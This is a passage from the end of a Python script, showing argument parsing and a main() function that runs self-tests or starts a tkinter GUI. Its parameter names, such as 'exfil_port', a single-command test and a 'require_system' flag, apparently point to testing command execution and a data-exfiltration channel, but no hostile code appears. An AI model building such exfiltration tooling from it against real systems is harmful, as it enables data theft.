        elif a == "--shot-state" and i + 1 < len(argv):
            opts["shot_state"] = argv[i + 1]
            i += 1
        i += 1
    return opts


def main():
    opts = parse_argv(sys.argv[1:])
    if opts["selftest"]:
        return selftest()
    if opts["agent_test"]:
        return agent_test(opts["out"])
    if opts["single_cmd_test"]:
        return single_cmd_test(opts["out"], cmd=opts["cmd"],
                               udp_port=opts["udp_port"],
                               http_port=opts["exfil_port"],
                               wait=opts["wait"], oe_dir=opts["oe_dir"],
                               require_system=opts["require_system"])
    if not TK_OK:
        sys.stderr.write("无法初始化 tkinter（%s）。\n" % TK_ERR)
        return 2
    root = tk.Tk()
    App(root, shot=opts["shot"], shot_state=opts["shot_state"])
    try:
        root.mainloop()
    except KeyboardInterrupt:
        pass
    return 0


if __name__ == "__main__":
    sys.exit(main())